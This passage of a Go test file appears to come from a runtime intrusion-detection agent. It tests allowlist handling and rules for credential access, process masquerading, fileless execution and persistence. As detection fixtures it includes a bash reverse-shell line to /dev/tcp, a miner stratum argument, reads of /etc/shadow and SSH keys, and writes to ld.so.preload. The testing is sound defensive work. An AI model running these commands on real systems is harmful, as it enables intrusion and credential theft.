		{Kind: models.RuntimeKindFileOpen, UID: 0, Comm: "perl", Exe: "/usr/bin/perl", Args: "/usr/bin/perl -U /usr/share/debconf/frontend /usr/sbin/needrestart -m u", FilePath: "/etc/shadow"},
		{Kind: models.RuntimeKindFileOpen, UID: 0, Comm: "perl", Exe: "/usr/bin/perl", Args: "/usr/bin/perl /usr/share/debconf/frontend /usr/sbin/needrestart -m", FilePath: "/etc/shadow"},
		{Kind: models.RuntimeKindFileOpen, UID: 0, Comm: "perl", Exe: "/usr/bin/perl", Args: "/usr/bin/perl /usr/share/debconf/frontend /usr/sbin/needrestart -m z", FilePath: "/etc/shadow"},
		{Kind: models.RuntimeKindFileOpen, UID: 0, Comm: "perl", Exe: "/usr/bin/perl", Args: "/usr/bin/perl /usr/share/debconf/frontend /usr/sbin/needrestart -m u extra", FilePath: "/etc/shadow"},
	}
	for i, evt := range blocked {
		got, ok := EvaluateEvent(&evt)
		if !ok || got.RuleID != RuleCredentialAccess {
			t.Errorf("blocked[%d] not flagged: %q ok=%v", i, got.RuleID, ok)
		}
	}
	allowed := models.RuntimeEvent{
		Kind: models.RuntimeKindFileOpen, UID: 0, Comm: "perl", Exe: "/usr/bin/perl",
		Args: "/usr/bin/perl /usr/share/debconf/frontend /usr/sbin/needrestart -q -m u -r a -n", FilePath: "/etc/shadow",
	}
	if got, ok := EvaluateEvent(&allowed); ok {
		t.Errorf("strict valid needrestart args flagged: %s", got.RuleID)
	}
}

func TestScopedAllowlistRecomputesSeverity(t *testing.T) {
	allowlist := []string{"runtime-memfd-exec:/dev/shm/hstgr."}
	crypto := models.RuntimeEvent{
		Kind: models.RuntimeKindExec, Comm: "hstgr", Exe: "/dev/shm/hstgr.x/f",
		Args:     "/dev/shm/hstgr.x/f -o stratum+tcp://pool.example:3333",
		Severity: models.SeverityCritical, RuleID: RuleMemfdExec, RuleTitle: "fileless", MITRETechnique: "T1620",
	}
	match, ok := EvaluateEventWithAllowlist(&crypto, allowlist)
	if !ok || match.RuleID != RuleCryptoMiner {
		t.Fatalf("scoped suppression did not fall through to crypto miner: %q ok=%v", match.RuleID, ok)
	}
	if crypto.Severity != models.SeverityHigh {
		t.Errorf("severity = %q, want %q", crypto.Severity, models.SeverityHigh)
	}
	if crypto.RuleID != RuleCryptoMiner || crypto.RuleTitle != match.Title || crypto.MITRETechnique != match.MITRETechnique {
		t.Errorf("metadata not updated: %+v", crypto)
	}
	none := models.RuntimeEvent{
		Kind: models.RuntimeKindExec, Comm: "hstgr", Exe: "/dev/shm/hstgr.x/f",
		Args:     "/dev/shm/hstgr.x/f --status",
		Severity: models.SeverityCritical, RuleID: RuleMemfdExec, RuleTitle: "fileless", MITRETechnique: "T1620",
	}
	if match, ok := EvaluateEventWithAllowlist(&none, allowlist); ok {
		t.Fatalf("unexpected match after scoped suppression: %q", match.RuleID)
	}
	if none.RuleID != "" || none.RuleTitle != "" || none.MITRETechnique != "" || none.Severity != models.SeverityInfo {
		t.Errorf("suppressed event not cleared: %+v", none)
	}
}

func TestAllowlistRejectsNonSingleEventRuleScopes(t *testing.T) {
	for _, raw := range []string{
		"runtime-canary-access:/etc/vulnfrog/canary",
		"runtime-agentic-attack-chain:anything",
	} {
		if scope, matcher := parseAllowlistEntry(raw); scope != "" || matcher != "" {
			t.Errorf("parseAllowlistEntry(%q) = (%q, %q), want rejected", raw, scope, matcher)
		}
	}
}

func TestRuntimeAllowlistScopedPathGlobWithArgs(t *testing.T) {
	allowlist := []string{"runtime-memfd-exec:/dev/shm/hstgr.*/f --top 15 --top-memory 3 --interval 250ms --host --hash-min-cpu 20"}
	matching := models.RuntimeEvent{
		Kind: models.RuntimeKindExec,
		Comm: "f",
		Exe:  "/dev/shm/hstgr.ab12CD/f",
		Args: "f --top 15 --top-memory 3 --interval 250ms --host --hash-min-cpu 20",
	}
	if match, ok := EvaluateEventWithAllowlist(&matching, allowlist); ok {
		t.Fatalf("matching glob event not suppressed: %s", match.RuleID)
	}
	if !MatchesAllowlistForRule(&matching, RuleMemfdExec, allowlist) {
		t.Error("matching glob event did not match its scoped rule")
	}
	rejected := []models.RuntimeEvent{
		{Kind: models.RuntimeKindExec, Comm: "f", Exe: "/dev/shm/hstgr.ab12/evil", Args: "f --top 15 --top-memory 3 --interval 250ms --host --hash-min-cpu 20"},
		{Kind: models.RuntimeKindExec, Comm: "f", Exe: "/dev/shm/hstgr.ab12/sub/f", Args: "f --top 15 --top-memory 3 --interval 250ms --host --hash-min-cpu 20"},
		{Kind: models.RuntimeKindExec, Comm: "f", Exe: "/dev/shm/other/f", Args: "f --top 15 --top-memory 3 --interval 250ms --host --hash-min-cpu 20"},
		{Kind: models.RuntimeKindExec, Comm: "f", Exe: "/dev/shm/hstgr.ab12CD/f", Args: "f --top 15 --top-memory 3 --interval 250ms --host --hash-min-cpu 21"},
		{Kind: models.RuntimeKindExec, Comm: "f", Exe: "/dev/shm/hstgr.ab12CD/f", Args: "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1"},
		{Kind: models.RuntimeKindExec, Comm: "f", Exe: "/dev/shm/evil", Args: "f --top 15 --top-memory 3 --interval 250ms --host --hash-min-cpu 20"},
		{Kind: models.RuntimeKindExec, Comm: "bash", Exe: "/usr/bin/bash", Args: "/dev/shm/hstgr.ab12CD/f --top 15 --top-memory 3 --interval 250ms --host --hash-min-cpu 20"},
		{Kind: models.RuntimeKindExec, Comm: "f", Exe: "/dev/shm/hstgr.ab12CD/f", Args: "/tmp/other/f --top 15 --top-memory 3 --interval 250ms --host --hash-min-cpu 20"},
	}
	for i, evt := range rejected {
		if MatchesAllowlistForRule(&evt, RuleMemfdExec, allowlist) {
			t.Errorf("rejected[%d] wrongly matched glob allowlist", i)
		}
		if match, ok := EvaluateEventWithAllowlist(&evt, allowlist); !ok || match.Severity != models.SeverityCritical {
			t.Errorf("rejected[%d] not detected as critical: %q ok=%v", i, match.RuleID, ok)
		}
	}
}

func TestRuntimeAllowlistScopedPathGlobWithoutArgs(t *testing.T) {
	allowlist := []string{"runtime-memfd-exec:/dev/shm/hstgr.*/f"}
	allowed := models.RuntimeEvent{Kind: models.RuntimeKindExec, Comm: "f", Exe: "/dev/shm/hstgr.XyZ9/f"}
	if match, ok := EvaluateEventWithAllowlist(&allowed, allowlist); ok {
		t.Fatalf("allowed glob event not suppressed: %s", match.RuleID)
	}
	rejected := []models.RuntimeEvent{
		{Kind: models.RuntimeKindExec, Comm: "evil", Exe: "/dev/shm/evil"},
		{Kind: models.RuntimeKindExec, Comm: "f", Exe: "/dev/shm/hstgr.XyZ9/sub/f"},
		{Kind: models.RuntimeKindExec, Comm: "f", Exe: "/dev/shm/evil", Args: "/dev/shm/hstgr.XyZ9/f"},
		{Kind: models.RuntimeKindExec, Comm: "f", Exe: "/dev/shm/hstgr.XyZ9/f", Args: "f --top 15" + truncatedCmdlineMarker},
		{Kind: models.RuntimeKindExec, Comm: "f", Exe: "/dev/shm/hstgr.XyZ9/f", Args: "f --top\x00 15"},
	}
	for i, evt := range rejected {
		if MatchesAllowlistForRule(&evt, RuleMemfdExec, allowlist) {
			t.Errorf("rejected[%d] wrongly matched glob allowlist", i)
		}
		if match, ok := EvaluateEventWithAllowlist(&evt, allowlist); !ok || match.RuleID != RuleMemfdExec || match.Severity != models.SeverityCritical {
			t.Errorf("rejected[%d] not detected as critical memfd exec: %q ok=%v", i, match.RuleID, ok)
		}
	}
	defaultShm := models.RuntimeEvent{Kind: models.RuntimeKindExec, Comm: "evil", Exe: "/dev/shm/evil"}
	if match, ok := EvaluateEventWithAllowlist(&defaultShm, nil); !ok || match.RuleID != RuleMemfdExec || match.Severity != models.SeverityCritical {
		t.Fatalf("default /dev/shm exec with empty allowlist not flagged: %q ok=%v", match.RuleID, ok)
	}
}

func TestValidateRuntimeAllowlist(t *testing.T) {
	valid := []string{
		"/dev/shm/hstgr.",
		"custom-monitor",
		"198.51.100.5",
		"[2001:db8::1]:443",
		"runtime-suspicious-outbound:[2001:db8::1]:443",
		"runtime-memfd-exec:/dev/shm/hstgr.*/f --top 15 --top-memory 3 --interval 250ms --host --hash-min-cpu 20",
		"runtime-memfd-exec:/dev/shm/hstgr.*/f",
		"/dev/shm/hstgr.*/f",
		"/opt/app/worker-*/bin/run",
		" /dev/shm/hstgr. ",
		"",
	}
	got, err := ValidateRuntimeAllowlist(valid)
	if err != nil {
		t.Fatalf("ValidateRuntimeAllowlist(valid) error: %v", err)
	}
	want := []string{
		"/dev/shm/hstgr.",
		"custom-monitor",
		"198.51.100.5",
		"[2001:db8::1]:443",
		"runtime-suspicious-outbound:[2001:db8::1]:443",
		"runtime-memfd-exec:/dev/shm/hstgr.*/f --top 15 --top-memory 3 --interval 250ms --host --hash-min-cpu 20",
		"runtime-memfd-exec:/dev/shm/hstgr.*/f",
		"/dev/shm/hstgr.*/f",
		"/opt/app/worker-*/bin/run",
	}
	if len(got) != len(want) {
		t.Fatalf("ValidateRuntimeAllowlist = %#v, want %#v", got, want)
	}
	for i := range want {
		if got[i] != want[i] {
			t.Errorf("ValidateRuntimeAllowlist[%d] = %q, want %q", i, got[i], want[i])
		}
	}
	invalid := []string{
		"*",
		"runtime-memfd-exec:*",
		"/*",
		"/dev/shm/*",
		"runtime-memfd-exec:/dev/shm/*",
		"/dev/shm/*/f",
		"/tmp/*",
		"/dev/shm/**/f",
		"sh*",
		"/dev/shm/hstgr.[",
		"/dev/shm/hstgr.*/../f",
		"runtime-memfd-exec:/dev/shm/../*",
		"/a*/b",
		"/dev/shm/hstgr.*/f\x00",
		"/dev/shm/hstgr.*/bin-*/f",
		"/opt/a*/b*/run",
		"/dev/shm/hstgr.[a/b]/f",
	}
	for _, entry := range invalid {
		if _, err := ValidateRuntimeAllowlist([]string{entry}); err == nil {
			t.Errorf("ValidateRuntimeAllowlist(%q) succeeded, want error", entry)
		}
	}
	if err := ValidateRuntimeAllowlistEntry("/dev/shm/hstgr.[a/b]/f"); err == nil {
		t.Error("ValidateRuntimeAllowlistEntry accepted slash inside character class")
	}
	if _, err := ValidateRuntimeAllowlist([]string{"/opt/app/worker-*/bin/run"}); err != nil {
		t.Errorf("valid worker glob rejected: %v", err)
	}
	if key := AllowlistDedupKey("runtime-memfd-exec:/dev/shm/hstgr.*/f --Top 15"); key != "runtime-memfd-exec:/dev/shm/hstgr.*/f --Top 15" {
		t.Errorf("glob dedup key = %q", key)
	}
	if key := AllowlistDedupKey("/dev/shm/hstgr.*/f"); key != "/dev/shm/hstgr.*/f" {
		t.Errorf("unscoped glob dedup key = %q", key)
	}
}

func TestAllowlistPathGlobCharClassSegmentBoundary(t *testing.T) {
	allowlist := []string{"/dev/shm/hstgr.[^z]/f"}
	evt := models.RuntimeEvent{Kind: models.RuntimeKindExec, Comm: "f", Exe: "/dev/shm/hstgr.a/b/f"}
	if MatchesAllowlistForRule(&evt, RuleMemfdExec, allowlist) {
		t.Fatal("character class matched across slash boundary")
	}
	if _, ok := EvaluateEventWithAllowlist(&evt, allowlist); !ok {
		t.Fatal("slash-crossing candidate was suppressed")
	}
	valid := models.RuntimeEvent{Kind: models.RuntimeKindExec, Comm: "f", Exe: "/dev/shm/hstgr.a/f"}
	if !MatchesAllowlistForRule(&valid, RuleMemfdExec, allowlist) {
		t.Fatal("single-segment glob candidate did not match")
	}
}

func TestAllowlistPathGlobRejectsMalformedArgsForNonExecEvents(t *testing.T) {
	allowlist := []string{"/dev/shm/hstgr.*/f"}
	valid := []models.RuntimeEvent{
		{Kind: models.RuntimeKindFileOpen, Comm: "f", Exe: "/dev/shm/hstgr.XyZ9/f", FilePath: "/dev/shm/hstgr.XyZ9/f", Args: "f"},
		{Kind: models.RuntimeKindNetConnect, Comm: "f", Exe: "/dev/shm/hstgr.XyZ9/f", DestIP: "198.51.100.5", DestPort: 443, Args: "f"},
	}
	for i, evt := range valid {
		if !MatchesAllowlist(&evt, allowlist) {
			t.Errorf("valid[%d] did not match allowlist glob", i)
		}
	}
	malformed := []models.RuntimeEvent{
		{Kind: models.RuntimeKindFileOpen, Comm: "f", Exe: "/dev/shm/hstgr.XyZ9/f", FilePath: "/dev/shm/hstgr.XyZ9/f", Args: "f --top 15" + truncatedCmdlineMarker},
		{Kind: models.RuntimeKindFileOpen, Comm: "f", Exe: "/dev/shm/hstgr.XyZ9/f", FilePath: "/dev/shm/hstgr.XyZ9/f", Args: "f --top\x00 15"},
		{Kind: models.RuntimeKindNetConnect, Comm: "f", Exe: "/dev/shm/hstgr.XyZ9/f", DestIP: "198.51.100.5", DestPort: 443, Args: "f --top 15" + truncatedCmdlineMarker},
		{Kind: models.RuntimeKindNetConnect, Comm: "f", Exe: "/dev/shm/hstgr.XyZ9/f", DestIP: "198.51.100.5", DestPort: 443, Args: "f --top\x00 15"},
	}
	for i, evt := range malformed {
		if MatchesAllowlist(&evt, allowlist) {
			t.Errorf("malformed[%d] matched allowlist glob despite malformed args", i)
		}
	}
}

func TestAllowlistFilePathGlobMatchesWithKnownExecutable(t *testing.T) {
	evt := models.RuntimeEvent{
		Kind:     models.RuntimeKindFileOpen,
		Comm:     "cat",
		Exe:      "/usr/bin/cat",
		FilePath: "/root/.ssh/id_rsa",
		Args:     "cat /root/.ssh/id_rsa",
		UID:      1000,
	}
	allowlist := []string{RuleCredentialAccess + ":/root/.ssh/id_*"}
	if !MatchesAllowlistForRule(&evt, RuleCredentialAccess, allowlist) {
		t.Fatal("file-path glob failed to match FilePath when Exe was populated")
	}
	if _, ok := EvaluateEventWithAllowlist(&evt, allowlist); ok {
		t.Fatal("credential access event matching scoped file-path glob was not suppressed")
	}
}

func TestIsWriteOpenFlagsPortable(t *testing.T) {
	cases := []struct {
		name  string
		flags uint32
		want  bool
	}{
		{"zero", 0, false},
		{"access mode only", OpenFlagAccMode, false},
		{"write only", OpenFlagWrOnly, true},
		{"read write", OpenFlagRdWr, true},
		{"create", OpenFlagCreat, true},
		{"trunc", OpenFlagTrunc, true},
		{"write create trunc", OpenFlagWrOnly | OpenFlagCreat | OpenFlagTrunc, true},
		{"path only", OpenFlagPath, false},
		{"path with write", OpenFlagPath | OpenFlagWrOnly, false},
		{"path with create", OpenFlagPath | OpenFlagCreat, false},
	}
	for _, tc := range cases {
		if got := IsWriteOpenFlags(tc.flags); got != tc.want {
			t.Errorf("%s: IsWriteOpenFlags(%#x) = %v, want %v", tc.name, tc.flags, got, tc.want)
		}
	}
}

func TestExeDeletedAndOpenFlagsLogRoundTrip(t *testing.T) {
	flags := OpenFlagWrOnly | OpenFlagCreat
	original := models.RuntimeEvent{
		ID:             "rte_roundtrip",
		Kind:           models.RuntimeKindFileOpen,
		Severity:       models.SeverityCritical,
		Comm:           "sh",
		Exe:            "/usr/sbin/sshd",
		ExeDeleted:     true,
		FilePath:       "/etc/ld.so.preload",
		OpenFlags:      flags,
		RuleID:         RulePreloadPersistence,
		RuleTitle:      "Persistence file write attempt detected",
		MITRETechnique: "T1574.006",
	}
	logEvt := EventToLogEvent(original)
	if logEvt.Fields["exe_deleted"] != "true" {
		t.Errorf("exe_deleted field = %q, want true", logEvt.Fields["exe_deleted"])
	}
	if want := strconv.FormatUint(uint64(flags), 10); logEvt.Fields["open_flags"] != want {
		t.Errorf("open_flags field = %q, want %q", logEvt.Fields["open_flags"], want)
	}
	roundTripped := LogEventToRuntimeEvent(logEvt)
	if !roundTripped.ExeDeleted {
		t.Error("ExeDeleted not preserved on log round-trip")
	}
	if roundTripped.OpenFlags != flags {
		t.Errorf("OpenFlags = %#x, want %#x", roundTripped.OpenFlags, flags)
	}
	if roundTripped.Exe != original.Exe || roundTripped.FilePath != original.FilePath {
		t.Errorf("fields not preserved: %+v", roundTripped)
	}

	plain := EventToLogEvent(models.RuntimeEvent{Kind: models.RuntimeKindExec, Comm: "ls", Exe: "/usr/bin/ls"})
	if _, ok := plain.Fields["exe_deleted"]; ok {
		t.Error("exe_deleted field emitted when false")
	}
	if _, ok := plain.Fields["open_flags"]; ok {
		t.Error("open_flags field emitted when zero")
	}
	parsed := LogEventToRuntimeEvent(models.SecurityLogEvent{
		Fields: map[string]string{"exe_deleted": " TRUE ", "open_flags": " 65 "},
	})
	if !parsed.ExeDeleted {
		t.Error("exe_deleted TRUE not parsed")
	}
	if parsed.OpenFlags != 65 {
		t.Errorf("open_flags parsed = %d, want 65", parsed.OpenFlags)
	}
}

func TestFakeKernelThreadCommGrammar(t *testing.T) {
	valid := []string{
		"kthreadd", "[kthreadd]",
		"ksoftirqd/0", "ksoftirqd/12",
		"migration/0", "migration/3",
		"kworker/0:1", "kworker/1:2H", "kworker/u16:3L", "kworker/0:12K", "[kworker/0:1]",
	}
	for _, comm := range valid {
		if !isFakeKernelThreadComm(comm) {
			t.Errorf("isFakeKernelThreadComm(%q) = false, want true", comm)
		}
	}
	invalid := []string{
		"", "kthreadd2", "kworker", "kworker/", "kworker/:", "kworker/:1", "kworker/0:",
		"kworker/foo:bar", "kworker/u:1", "kworker/0:1X", "kworker/0:1h", "kworker/0:1HH",
		"kworker/0:1:2", "ksoftirqd/", "ksoftirqd/x", "migration/", "migration/x",
		"[kworker/0:1", "kforce",
	}
	for _, comm := range invalid {
		if isFakeKernelThreadComm(comm) {
			t.Errorf("isFakeKernelThreadComm(%q) = true, want false", comm)
		}
	}
}

func TestProcessMasqueradeRule(t *testing.T) {
	positives := []models.RuntimeEvent{
		{Kind: models.RuntimeKindExec, Comm: "kthreadd", Exe: "/tmp/kthreadd", PID: 100, PPID: 1},
		{Kind: models.RuntimeKindExec, Comm: "ksoftirqd/0", Exe: "/usr/bin/fake", PID: 100, PPID: 1},
		{Kind: models.RuntimeKindExec, Comm: "migration/1", Exe: "/usr/bin/fake", PID: 100, PPID: 1},
		{Kind: models.RuntimeKindExec, Comm: "[kworker/0:1]", Exe: "/usr/bin/fake", PID: 100, PPID: 1},
		{Kind: models.RuntimeKindExec, Comm: "kworker/u16:2H", Exe: "/usr/bin/fake", PID: 100, PPID: 1},
		{Kind: models.RuntimeKindExec, Comm: "sshd", Exe: "/tmp/sshd"},
		{Kind: models.RuntimeKindExec, Comm: "nginx: worker process", Exe: "/tmp/nginx"},
		{Kind: models.RuntimeKindExec, Comm: "redis-server *:6379", Exe: "/var/tmp/redis-server"},
		{Kind: models.RuntimeKindExec, Comm: "postgres", Exe: "/var/tmp/postgres"},
		{Kind: models.RuntimeKindExec, Comm: "mysqld", Exe: "/opt/app/.evil/mysqld"},
		{Kind: models.RuntimeKindExec, Comm: "mariadbd", Exe: "/home/u/.hidden/mariadbd"},
		{Kind: models.RuntimeKindExec, Comm: "systemd", Exe: "/tmp/systemd"},
		{Kind: models.RuntimeKindExec, Comm: "dockerd", Exe: "/tmp/dockerd"},
		{Kind: models.RuntimeKindExec, Comm: "containerd", Exe: "/tmp/containerd"},
		{Kind: models.RuntimeKindNetConnect, Comm: "sshd", Exe: "/tmp/sshd", DestIP: "185.220.101.47", DestPort: 443},
		{Kind: models.RuntimeKindFileOpen, Comm: "nginx", Exe: "/tmp/nginx", FilePath: "/etc/hosts"},
		{Kind: "", Comm: "kworker/0:1", Exe: "/tmp/x"},
	}
	for _, evt := range positives {
		v := newEvalView(&evt)
		if !v.isProcessMasquerade() {
			t.Errorf("isProcessMasquerade false for %+v", evt)
			continue
		}
		got, ok := EvaluateEvent(&evt)
		if !ok || got.RuleID != RuleProcessMasquerade || got.Severity != models.SeverityCritical || got.MITRETechnique != "T1036.004" {
			t.Errorf("EvaluateEvent(%+v) = (%+v, %v), want %s critical T1036.004", evt, got, ok, RuleProcessMasquerade)
		}
	}

	pseudoKernel := []models.RuntimeEvent{
		{Kind: models.RuntimeKindExec, Comm: "kworker/0:1", Exe: "/tmp/fake", PID: 2},
		{Kind: models.RuntimeKindExec, Comm: "kworker/0:1", Exe: "/tmp/fake", PPID: 2},
	}
	for _, evt := range pseudoKernel {
		v := newEvalView(&evt)
		if v.isProcessMasquerade() {
			t.Errorf("PID/PPID 2 kernel thread fixture matched masquerade: %+v", evt)
		}
	}
	for _, evt := range []models.RuntimeEvent{
		{Kind: models.RuntimeKindPrivEsc, Comm: "kworker/0:1", Exe: "/tmp/x", UID: 1000},
		{Kind: models.RuntimeKindNetBind, Comm: "kworker/0:1", Exe: "/tmp/x"},
	} {
		v := newEvalView(&evt)
		if v.isProcessMasquerade() {
			t.Errorf("kind %q should not match masquerade: %+v", evt.Kind, evt)
		}
	}
}

func TestProcessMasqueradeExclusions(t *testing.T) {
	negatives := []models.RuntimeEvent{
		{Kind: models.RuntimeKindExec, Comm: "kworker/0:1", Exe: "/bin/busybox"},
		{Kind: models.RuntimeKindExec, Comm: "sshd: root", Exe: "/bin/busybox"},
		{Kind: models.RuntimeKindExec, Comm: "(sd-pam)", Exe: "/usr/lib/systemd/systemd"},
		{Kind: models.RuntimeKindExec, Comm: "sshd: root@pts/0", Exe: "/usr/sbin/sshd"},
		{Kind: models.RuntimeKindExec, Comm: "nginx: worker process", Exe: "/usr/sbin/nginx"},
		{Kind: models.RuntimeKindExec, Comm: "kworker", Exe: "/usr/bin/java"},
		{Kind: models.RuntimeKindExec, Comm: "kworker/:", Exe: "/usr/bin/java"},
		{Kind: models.RuntimeKindExec, Comm: "kworker/foo:bar", Exe: "/usr/bin/java"},
		{Kind: models.RuntimeKindExec, Comm: "sshd", Exe: "/usr/sbin/sshd (deleted)", ExeDeleted: true},
		{Kind: models.RuntimeKindExec, Comm: "redis-server", Exe: "/usr/bin/redis-server", PID: 1},
		{Kind: models.RuntimeKindExec, Comm: "runc", Exe: "/memfd:runc_cloned:/proc/self/exe"},
		{Kind: models.RuntimeKindExec, Comm: "exe", Exe: "/memfd:runc_cloned:/proc/self/exe (deleted)"},
		{Kind: models.RuntimeKindExec, Comm: "runc:[0:PARENT]", Exe: "/memfd:runc_cloned:/proc/self/exe"},
		{Kind: models.RuntimeKindExec, Comm: "runc:[1:CHILD]", Exe: "/memfd:runc_cloned:/proc/self/exe"},
		{Kind: models.RuntimeKindExec, Comm: "runc:[2:INIT]", Exe: "/memfd:runc_cloned:/proc/self/exe (deleted)"},
		{Kind: models.RuntimeKindExec, Comm: "runc", Exe: "/usr/bin/runc", Args: "/proc/self/fd/3 memfd:payload"},
		{Kind: models.RuntimeKindExec, Comm: "kthreadd", Exe: ""},
		{Kind: models.RuntimeKindExec, Comm: "sshd", Exe: ""},
		{Kind: models.RuntimeKindExec, Comm: "nginx", Exe: "/home/user/.local/bin/nginx"},
	}
	for _, evt := range negatives {
		v := newEvalView(&evt)
		if v.isProcessMasquerade() {
			t.Errorf("negative fixture matched process masquerade: %+v", evt)
		}
		if got, ok := EvaluateEvent(&evt); ok && got.RuleID == RuleProcessMasquerade {
			t.Errorf("EvaluateEvent matched masquerade for negative fixture %+v", evt)
		}
	}
	for _, comm := range []string{"runc", "exe", "runc:[0:PARENT]", "runc:[1:CHILD]", "runc:[2:INIT]"} {
		for _, exe := range []string{"/memfd:runc_cloned:/proc/self/exe", "/memfd:runc_cloned:/proc/self/exe (deleted)"} {
			evt := models.RuntimeEvent{Kind: models.RuntimeKindExec, Comm: comm, Exe: exe}
			if got, ok := EvaluateEvent(&evt); ok {
				t.Errorf("legitimate runc self-clone comm=%q exe=%q matched %q", comm, exe, got.RuleID)
			}
		}
	}
}

func TestExecutableIdentityHelpers(t *testing.T) {
	memfdTrue := []string{"/memfd:evil", "memfd:evil", "/proc/self/fd/3 memfd:payload", " /memfd:evil (deleted) "}
	for _, exe := range memfdTrue {
		if !isMemfdExe(exe) {
			t.Errorf("isMemfdExe(%q) = false, want true", exe)
		}
	}
	memfdFalse := []string{"", "/usr/bin/my-memfd:tool", "/proc/self/fd/3", "/usr/bin/ls"}
	for _, exe := range memfdFalse {
		if isMemfdExe(exe) {
			t.Errorf("isMemfdExe(%q) = true, want false", exe)
		}
	}
	if isLegitimateRuncMemfd(nil) {
		t.Fatal("nil event legitimate runc memfd")
	}
	if isLegitimateRuncMemfd(&models.RuntimeEvent{Comm: "bash", Exe: "/memfd:runc_cloned:/proc/self/exe"}) {
		t.Fatal("wrong comm treated as legitimate runc memfd")
	}
	if isLegitimateRuncMemfd(&models.RuntimeEvent{Comm: "runc", Exe: "/memfd:runc_cloned:/proc/self/exe2"}) {
		t.Fatal("prefix-extended runc memfd treated as legitimate")
	}

	for _, exe := range []string{"/tmp/x", "/var/tmp/x", "/dev/shm/x"} {
		if !isVolatileExePath(exe) {
			t.Errorf("isVolatileExePath(%q) = false", exe)
		}
	}
	for _, exe := range []string{"/usr/bin/x", "/tmp", "/tmpfoo/x", ""} {
		if isVolatileExePath(exe) {
			t.Errorf("isVolatileExePath(%q) = true", exe)
		}
	}
	hiddenTrue := []string{"/home/u/.evil/a", "/home/u/.unknown/bin/tool", "/opt/.hidden/x"}
	for _, exe := range hiddenTrue {
		if !isSuspiciousHiddenDirExe(exe) {
			t.Errorf("isSuspiciousHiddenDirExe(%q) = false, want true", exe)
		}
	}
	hiddenFalse := []string{"/home/u/.local/bin/a", "/home/u/.cargo/bin/rustc", "/opt/tool", "/", "relative/.evil/tool", "/tmp/../.evil/tool"}
	for _, exe := range hiddenFalse {
		if isSuspiciousHiddenDirExe(exe) {
			t.Errorf("isSuspiciousHiddenDirExe(%q) = true, want false", exe)
		}
	}
	malicious := []models.RuntimeEvent{
		{Exe: "/memfd:evil"},
		{Exe: "/tmp/x"},
		{Exe: "/var/tmp/x"},
		{Exe: "/dev/shm/x"},
		{Exe: "/home/u/.evil/x"},
	}
	for _, evt := range malicious {
		if !isUntrustedMaliciousExe(&evt) {
			t.Errorf("isUntrustedMaliciousExe(%+v) = false, want true", evt)
		}
	}
	trusted := []models.RuntimeEvent{
		{}, {Exe: "   "}, {Exe: "/usr/bin/x"}, {Exe: "/home/u/.local/bin/x"},
		{Comm: "runc", Exe: "/memfd:runc_cloned:/proc/self/exe"},
		{Exe: "/usr/bin/my-memfd:tool"},
	}
	for _, evt := range trusted {
		if isUntrustedMaliciousExe(&evt) {
			t.Errorf("isUntrustedMaliciousExe(%+v) = true, want false", evt)
		}
	}

	deleted := []models.RuntimeEvent{
		{ExeDeleted: true, Exe: "/tmp/x (deleted)"},
		{ExeDeleted: true, Exe: "/opt/tool (deleted)"},
		{ExeDeleted: true, Exe: "/memfd:evil (deleted)"},
	}
	for _, evt := range deleted {
		if !isSuspiciousDeletedExe(&evt) {
			t.Errorf("isSuspiciousDeletedExe(%+v) = false, want true", evt)
		}
	}
	notDeleted := []models.RuntimeEvent{
		{ExeDeleted: false, Exe: "/tmp/x"},
		{ExeDeleted: true, Exe: "/usr/bin/sshd (deleted)"},
		{ExeDeleted: true, Exe: "/usr/sbin/apt (deleted)"},
		{ExeDeleted: true, Comm: "runc", Exe: "/memfd:runc_cloned:/proc/self/exe (deleted)"},
		{ExeDeleted: true, Exe: ""},
		{ExeDeleted: true, Exe: "   "},
	}
	for _, evt := range notDeleted {
		if isSuspiciousDeletedExe(&evt) {
			t.Errorf("isSuspiciousDeletedExe(%+v) = true, want false", evt)
		}
	}

	trustedWriters := []models.RuntimeEvent{
		{Exe: "/usr/bin/dpkg"}, {Exe: "/usr/bin/apt-get"}, {Exe: "/usr/lib/systemd/systemd"},
		{Exe: "/usr/local/bin/vulnfrog-agent"}, {Exe: "/sbin/apk"}, {Exe: "/usr/bin/rpm"},
		{Exe: "/usr/bin/dnf"}, {Exe: "/usr/bin/yum"},
	}
	for _, evt := range trustedWriters {
		if !isTrustedPersistenceWriter(&evt) {
			t.Errorf("isTrustedPersistenceWriter(%+v) = false, want true", evt)
		}
	}
	untrustedWriters := []models.RuntimeEvent{
		{}, {Comm: "dpkg"}, {Comm: "dpkg", Exe: ""}, {Exe: "/tmp/dpkg"},
		{Exe: "/usr/bin/bash"}, {Exe: "/usr/bin/curl"},
	}
	for _, evt := range untrustedWriters {
		if isTrustedPersistenceWriter(&evt) {
			t.Errorf("isTrustedPersistenceWriter(%+v) = true, want false", evt)
		}
	}

	legitimateTor := []models.RuntimeEvent{
		{Comm: "tor"}, {Comm: "tor", Exe: "/usr/bin/tor"}, {Comm: "relay", Exe: "/usr/bin/tor"},
		{Comm: "TOR"}, {Comm: "tor", Exe: "/usr/sbin/tor (deleted)"},
	}
	for _, evt := range legitimateTor {
		if !isLegitimateTorDaemon(&evt) {
			t.Errorf("isLegitimateTorDaemon(%+v) = false, want true", evt)
		}
	}
	for _, evt := range []models.RuntimeEvent{
		{Comm: "tor", Exe: "/tmp/tor"}, {Comm: "relay", Exe: "/tmp/tor"}, {Comm: "relay"},
	} {
		if isLegitimateTorDaemon(&evt) {
			t.Errorf("isLegitimateTorDaemon(%+v) = true, want false", evt)
		}
	}
}

func TestClassifyPersistencePathAndWritePredicate(t *testing.T) {
	cases := []struct {
		path  string
		sev   models.Severity
		mitre string
		ok    bool
	}{
		{"/etc/ld.so.preload", models.SeverityCritical, "T1574.006", true},
		{"/etc/ld.so.preload/../ld.so.preload", models.SeverityCritical, "T1574.006", true},
		{"/etc/crontab", models.SeverityHigh, "T1053.003", true},
		{"/etc/cron.d/job", models.SeverityHigh, "T1053.003", true},
		{"/etc/cron.d/.job.tmp", models.SeverityHigh, "T1053.003", true},
		{"/etc/cron.d/", "", "", false},
		{"/etc/cron.d", "", "", false},
		{"/etc/rc.local", models.SeverityHigh, "T1037.004", true},
		{"/etc/systemd/system/x.service", models.SeverityHigh, "T1543.002", true},
		{"/etc/systemd/system/.unit.tmp", models.SeverityHigh, "T1543.002", true},
		{"/etc/systemd/system/", "", "", false},
		{"/etc/systemd/system", "", "", false},
		{"/etc/.ld.so.preload.tmp", "", "", false},
		{"etc/ld.so.preload", "", "", false},
		{"./ld.so.preload", "", "", false},
		{"/tmp/ld.so.preload", "", "", false},
		{"/", "", "", false},
